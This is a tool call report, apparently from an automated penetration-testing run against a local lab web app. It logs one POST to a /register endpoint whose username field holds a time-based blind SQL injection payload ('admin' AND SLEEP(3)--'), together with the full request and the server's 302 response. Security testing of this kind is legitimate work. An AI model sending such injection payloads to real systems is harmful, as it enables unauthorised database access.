# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Identifier**: register_sqli_time_blind
- **Call ID**: 3ETWiy6PAItv4ZbNYvn4ww2FoIs

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
keyword: error
method: POST
post-params: username=admin' AND SLEEP(3)--&password=Test123!&first_name=Test&last_name=User&email=test@test.com
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32834/register
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32834/register)
[info] request packet (358 bytes):
POST /register HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 109

username=admin%27+AND+SLEEP%283%29--&password=Test123%21&first_name=Test&last_name=User&email=test%40test.com
[info] remote 127.0.0.1:32834 is open
[info] dns: 284ns, connect: 243.548µs, server: 2.051663ms, total: 12.940818ms
[info] response: HTTP/1.1 302 FOUND (body size: 199)
[info] request packet [size:358] saved to /home/djx/yakit-projects/temp/http-request-2209140218.txt
[info] response packet [size:582] saved to /home/djx/yakit-projects/temp/http-response-239115722.txt
[info] response packet (582 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 04:52:50 GMT
Content-Type: text/html; charset=utf-8
Location: /login
Vary: Cookie
Set-Cookie: session=eyJfZmxhc2hlcyI6W3siIHQiOlsibWVzc2FnZSIsIlJlZ2lzdHJhdGlvbiBzdWNjZXNzZnVsISBQbGVhc2UgbG9naW4uIl19XX0.ahu-og.sKP0JErAmvQo_n_9sAn-hogX2rA; HttpOnly; Path=/
Connection: close
Content-Length: 199

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/login">/login</a>. If not, click the link.

[info] searching keyword pattern: error
``````````

## STDERR

(empty)
